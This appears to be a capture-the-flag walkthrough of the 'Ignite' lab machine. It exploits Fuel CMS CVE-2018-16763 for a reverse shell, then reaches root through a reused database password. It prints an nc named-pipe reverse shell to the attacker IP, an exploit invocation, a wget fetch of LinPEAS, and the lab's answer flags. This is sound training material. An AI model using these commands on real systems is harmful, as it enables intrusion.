
# # Ignite (CVE-2018-16763) — CTF Walkthrough
  ![](images/10.png)

## Overview

- **Target:** `10.49.152.168` (also shown as `10.49.173.181` in browser screenshots)
    
- **Attacker IP:** `192.168.151.224`
    
- **Key Vulnerability:** CVE-2018-16763 (Fuel CMS `<= 1.4.1` Remote Code Execution)
    

## 1. Enumeration & Reconnaissance

We start with a service and script scan against the target using `nmap`:

Bash

```
nmap -sC -sV 10.49.152.168
```
![](images/1.png)
From the scan output and web screenshots:

- **Port 80/tcp** is open running **Apache httpd 2.4.18** on Ubuntu.
    
- `robots.txt` reveals a disallowed path: `/fuel/`.
    
- Browsing the web root displays the **Fuel CMS (Version 1.4)** getting-started page, and `/fuel` leads to the admin login portal (with setup notes referencing `admin:admin` credentials).
    ![](images/2.png)

## 2. Initial Access (CVE-2018-16763 RCE)

Searching for vulnerabilities affecting **Fuel CMS 1.4 / 1.4.1** points to **CVE-2018-16763** (EDB-ID: 50477), an unauthenticated Remote Code Execution flaw in Fuel CMS versions `<= 1.4.1`.

![](images/3.png)

1. Start a Netcat listener on the attacking machine (`192.168.151.224`) on port `4444`:
    
    Bash
    
    ```
    nc -lvnp 4444
    ```
    
2. Run the exploit script (`Fuel-Updated.py`) targeting the web application and passing the reverse shell listener details:
    
    Bash
    ![](images/4.png)
    
    ```
    python3 Fuel-Updated.py http://10.49.152.168 192.168.151.224 4444
    ```
    
    (The reverse shell payload uses a named pipe with `sh` and `nc`: `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.151.224 4444 >/tmp/f`.)
    
3. A connection is received on port `4444` as `www-data`.
    

## 3. User Flag

Once inside the shell, navigate to `/home/www-data` and read `flag.txt`:

Bash
![](images/5.png)
```
cd /home/www-data
ls
cat flag.txt
```

- **User Flag:** `6470e394cbf6dab6a91682cc8585059b`
    

## 4. Privilege Escalation Enumeration

To move from `www-data` to `root`, we perform local enumeration:

1. Check for SUID binaries:
    
    Bash
    
    ```
    find / -perm -4000 2>/dev/null
    ```
    
    This lists standard SUID binaries such as `/bin/su`, `/usr/bin/sudo`, `/usr/bin/pkexec`, `/bin/mount`, `/bin/umount`, `/usr/bin/passwd`, and others.
    ### Download LinPEAS

I hosted `linpeas.sh` on my attacker machine using a Python HTTP server.

On the attacker machine:
![](images/6.png)
```bash
python3 -m http.server 8000
```

On the target machine:

```bash
wget http://192.168.151.224:8000/linpeas.sh
```

Make the script executable:

```bash
chmod +x linpeas.sh
```

Execute LinPEAS:

```bash
./linpeas.sh
```
![](images/7.png)

### Important LinPEAS Findings

The enumeration revealed the following information:

- Operating System: Ubuntu 16.04.6 LTS
    
- Kernel: Linux 4.15.0-45-generic
    
- Current user: `www-data`
    
- Sudo version: 1.8.16
    
- MySQL listening on `127.0.0.1:3306`
    
- Apache running on port 80
    
- A potentially vulnerable USBCreator configuration was reported.
    

However, the most important finding was a database configuration file containing a plaintext password.

**Screenshot 4:** `images/linpeas-results.png`

## 6. Discovering Database Credentials

While examining the PHP configuration files, LinPEAS identified a password in:

```text
/var/www/html/fuel/application/config/database.php
```

The database configuration contained:

```php
'password' => 'mememe',
```

The discovered password was:

```text
mememe
```

I decided to test whether this password was reused by the root account.

## 7. Privilege Escalation – Root Access

I used the `su` command to switch to the root account.

```bash
su root
```
![](images/9.png)

When prompted for the password, I entered:

```text
mememe
```

The authentication was successful!

The shell prompt changed from:

```text
www-data@ubuntu:/var/www/html$
```

to:

```text
root@ubuntu:/var/www/html#
```

This confirmed that I had successfully obtained root privileges.

**Screenshot 5:** `images/root-shell.png`

## 8. Root Flag

I navigated to the root user's home directory.

```bash
cd /root
ls
```

Output:

```text
root.txt
```

I read the root flag:

```bash
cat root.txt
```

**Root Flag:**

```text
b9bbcb33e11b80be759c4e844862482d
```

**Screenshot 6:** `images/root-flag.png`

![](images/8.png)
## 9. Conclusion

In this machine, I learned how to:

1. Perform network reconnaissance using Nmap.
    
2. Identify a vulnerable Fuel CMS web application.
    
3. Obtain an initial foothold using a Python exploit.
    
4. Establish a reverse shell using Netcat.
    
5. Enumerate Linux SUID binaries.
    
6. Transfer and execute LinPEAS on a target machine.
    
7. Identify plaintext credentials in PHP configuration files.
    
8. Exploit password reuse to obtain root privileges.
    

### Final Flags

|Flag|Value|
|---|---|
|User|`6470e394cbf6dab6a91682cc8585059b`|
|Root|`b9bbcb33e11b80be759c4e844862482d`|

**Key Takeaway:** Always inspect application configuration files during privilege escalation. Plaintext credentials and password reuse can sometimes provide a much simpler path to root than kernel exploits.
